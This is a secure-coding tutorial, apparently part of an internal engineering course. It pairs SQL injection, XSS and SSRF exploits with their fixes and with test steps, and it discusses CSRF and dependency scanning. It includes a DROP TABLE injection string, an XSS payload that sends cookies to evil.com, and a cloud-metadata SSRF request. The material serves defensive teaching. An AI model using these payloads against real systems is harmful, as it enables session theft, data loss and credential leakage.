# Security Engineering Masterclass
## Book 2 — Application Vulnerabilities: Testing Each OWASP Category, Not Just Naming It

**Cross-reference:** vulnerability *definitions* (injection, broken access control, XSS, SSRF)
are in `BACKEND_FUNDAMENTALS.md` §4.4. CSRF's irrelevance to this repo's Bearer-token auth
model is in `backend-engineering-masterclass` Book 3 Part VI. **This book adds what neither
covers: how to actually verify each one is defended, with a concrete exploit attempt and its
matching fix** — the difference between knowing the vocabulary and being able to test for it,
per `qa-engineering-masterclass` Book 3's security-testing chapter.

---

## Production Story
A team's code review checklist has "no SQL injection" as a line item, checked off on every PR.
Six months later, a penetration test finds a genuine SQL injection in a rarely-touched admin
report generator — a string-concatenated query nobody flagged, because "no SQL injection" as a
checklist item with no actual verification step is functionally just a hope, not a control.
**This book exists because naming a vulnerability category isn't the same as having a real,
repeatable test for it.**

---

# Part I — SQL Injection: The Exploit and the Defense, Paired

## The actual exploit
```sql
-- vulnerable code:
db.query(`SELECT * FROM patients WHERE name = '${userInput}'`);
-- attacker sends userInput = "' OR '1'='1"
-- the query becomes:
SELECT * FROM patients WHERE name = '' OR '1'='1'  -- returns EVERY row, not zero
```
A more dangerous variant chains a second statement: `'; DROP TABLE patients; --` — whether
this specific payload works depends on the driver (many block multi-statement execution by
default), but the underlying flaw — user input becoming part of the query's actual **syntax**,
not just its **data** — is the same regardless.

## The defense, and why it's structural, not just "be careful"
```ts
// parameterized query — user input is NEVER interpreted as SQL syntax
db.query("SELECT * FROM patients WHERE name = $1", [userInput]);
```
The database driver sends the query **structure** and the **parameter values** as two
separate things over the wire — the value can never be reinterpreted as part of the query's
syntax, no matter what characters it contains. **This repo's own Supabase query builder**
(`.eq("name", userInput)`, per `DATA_LAYER_MASTERY.md`) compiles to exactly this parameterized
form underneath — genuinely safe by construction, not by developer discipline alone.

## How to actually test for it
Submit `' OR '1'='1`, `'; --`, and a few common payload variants into every text input
reaching a query, and confirm the response is either an error or the *expected, unaffected*
result — never an unexpectedly large result set (like every patient instead of one).

## Cheat sheet
```
The flaw: user input becomes query SYNTAX, not just data
Fix: parameterized queries — structure and values sent separately, never re-interpreted
Test: submit ' OR '1'='1 style payloads into every input reaching a query, verify no anomalous result
```

## Exercise
Find one real query in `apps/api/src/routes/sessions.ts` using the Supabase query builder.
Confirm it's parameterized by construction, and explain what the equivalent *vulnerable*
version would look like if someone rewrote it as raw string-concatenated SQL.

---

# Part II — XSS: The Exploit and the Defense, Paired

## The actual exploit
```jsx
// vulnerable: rendering unsanitized user input as raw HTML
<div dangerouslySetInnerHTML={{ __html: userComment }} />
// attacker submits userComment = "<img src=x onerror='fetch(`https://evil.com?c=`+document.cookie)'>"
// runs in every OTHER user's browser who views this comment, stealing their session
```
The attacker's JavaScript executes in the context of your site, with access to whatever the
victim's session has access to — cookies, local storage tokens, the ability to act as the
victim within the app.

## The defense — and why React mostly gives it to you for free
```jsx
// safe by default: React escapes this automatically
<div>{userComment}</div>
```
**React escapes interpolated values by default** — this is *why* `dangerouslySetInnerHTML`'s
name is a deliberate, loud warning: it's the explicit escape hatch out of React's default
protection, and reaching for it should always prompt "does this specific content genuinely
need to render as raw HTML, and if so, is it sanitized first" (via a library like DOMPurify),
never a default choice.

## How to actually test for it
Submit `<script>alert(1)</script>` and `<img src=x onerror=alert(1)>` into every text input
that gets displayed back to any user (not just the submitter) — confirm it renders as inert
text, never executes.

## Cheat sheet
```
The flaw: unsanitized user input rendered as executable HTML/JS in another user's browser
React's default {value} interpolation → escapes automatically. dangerouslySetInnerHTML → the deliberate escape hatch
Test: submit <script>/<img onerror> payloads into every input displayed to OTHER users
```

## Exercise
Find any place in `apps/web` where user-generated content (a patient name, a note field) is
rendered. Confirm it uses plain `{value}` interpolation, not `dangerouslySetInnerHTML`.

---

# Part III — CSRF: The Bridge, Not a Rebuild

`backend-engineering-masterclass` Book 3 Part VI already covers why this repo's Bearer-token
JWT auth model isn't classically CSRF-vulnerable — CSRF specifically exploits **ambient
cookie-based auth** a browser sends automatically to any site; a Bearer token in an
`Authorization` header is never sent automatically by the browser cross-site, so a malicious
site can't forge a request carrying it. **Worth restating precisely, since it's a common
interview trap:** this doesn't mean this repo is invulnerable to *everything* CSRF-adjacent —
if a cookie-based session mechanism were ever added alongside Bearer tokens, CSRF protection
would need to be reconsidered specifically for that new surface.

## Exercise
For a hypothetical feature in this repo using cookie-based session auth instead of Bearer
tokens, design the CSRF token mechanism you'd add, and explain precisely why it wasn't needed
for the existing Bearer-token-authenticated routes.

---

# Part IV — SSRF: The Exploit and the Defense, Paired

## The actual exploit
```ts
// vulnerable: fetching a URL the user controls, with no restriction
app.post("/fetch-preview", async (req, res) => {
  const response = await fetch(req.body.url);  // attacker controls this URL entirely
  res.json(await response.json());
});
// attacker sends url = "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
// — a cloud metadata endpoint, reachable only from INSIDE the server's own network,
// now reachable BY PROXY through your own server, potentially leaking cloud credentials
```
The server becomes an unwitting proxy, making requests to internal-only addresses on the
attacker's behalf — addresses the attacker could never reach directly from the outside.

## The defense
- **Allowlist, not blocklist**, of permitted destination hosts/schemes — a blocklist
  (blocking `169.254.169.254` specifically) is a losing game against DNS rebinding and other
  bypass techniques; an allowlist of genuinely expected destinations is structurally safer
- **Block private/internal IP ranges explicitly** if a full allowlist isn't feasible
  (`10.0.0.0/8`, `169.254.0.0/16`, `127.0.0.0/8`) — validated **after** DNS resolution, not
  just by string-matching the input URL, since an attacker can supply a public-looking hostname
  that resolves to an internal IP

## How to actually test for it
For any server-side "fetch this URL" feature, attempt to submit an internal IP range, a cloud
metadata endpoint address, and `localhost`/`127.0.0.1` — confirm each is rejected before the
actual outbound request is made.

## Cheat sheet
```
The flaw: server-side code fetches an attacker-controlled URL, proxying access to internal-only addresses
Fix: allowlist destinations (preferred), or block private IP ranges — validated AFTER DNS resolution
Test: submit cloud metadata IPs / localhost / private ranges into any server-side URL-fetching feature
```

## Exercise
Design the SSRF defense for a hypothetical "import a document from this URL" feature added to
this repo's ingestion pipeline (extending `rag-engineering-masterclass` Book 1) — what
validation would run before the server ever makes the outbound fetch?

---

# Part V — Secure Coding as an Ongoing Practice, Not a One-Time Checklist

## Dependency scanning — the vulnerability you didn't write yourself
`npm audit` (or Dependabot/Snyk running automatically) checks installed dependencies against
known-vulnerability databases — real, ongoing risk, since a dependency safe when installed can
become vulnerable later as new CVEs are disclosed against it. **This connects directly to
`GIT_DOCKER_DEVOPS.md`'s own honest gap** — that file names "no dependency vulnerability
scanning" as missing from this repo's real CI pipeline, making this a genuinely concrete,
already-identified improvement, not a hypothetical.

## Threat modeling — thinking like an attacker, before writing code
A lightweight, real practice: for a new feature, explicitly ask "what's the worst thing a
malicious user of this feature could do," before writing the implementation — the same
instinct behind this repo's own break-it drills (`RESUME_DEFENSE_PACK.md`), just moved
earlier, to design time instead of post-hoc verification.

## Secure defaults
`helmet()` (this repo's real choice, `backend-engineering-masterclass` Book 1) is exactly this
principle in practice — a library that sets a bundle of security headers **on by default**,
rather than requiring each one to be individually remembered and configured. **The general
principle:** default to the secure choice, and require an explicit opt-out for anything less
secure, rather than defaulting to insecure and requiring opt-in to safety.

## Common mistakes
- **A "no SQL injection" checklist item with no actual test behind it** — the Production
  Story's exact failure; a checklist without verification is a hope, not a control.
- **Treating dependency scanning as a one-time audit** instead of a continuous, automated CI
  check — a dependency safe today can have a CVE disclosed against it next month.
- **Threat modeling only after an incident**, instead of as a routine design-time practice for
  new features before they ship.

## Mental model
**Secure coding isn't a phase that finishes — it's dependency scanning that never stops
running, defaults that are safe unless deliberately overridden, and a habit of asking "how
would I break this" before someone else does, at design time, not just at review time.**

## Cheat sheet
```
npm audit / Dependabot / Snyk → continuous, not one-time — a dependency's risk can change after install
Threat modeling → "what's the worst a malicious user could do" — asked at DESIGN time, not just after
Secure defaults (helmet-style) → safe unless deliberately opted out, never the reverse
```

## Exercise
This repo's own `GIT_DOCKER_DEVOPS.md` names dependency scanning as a real, missing CI step.
Design the exact CI job you'd add (tool, trigger, and what should happen on a detected
high-severity vulnerability — block the merge, or just warn) to close that specific gap.

---

# Series Roadmap
- Book 1 — Identity & Access
- **Book 2 (this book)** — Application Vulnerabilities
- **Book 3** — Data Protection & Response
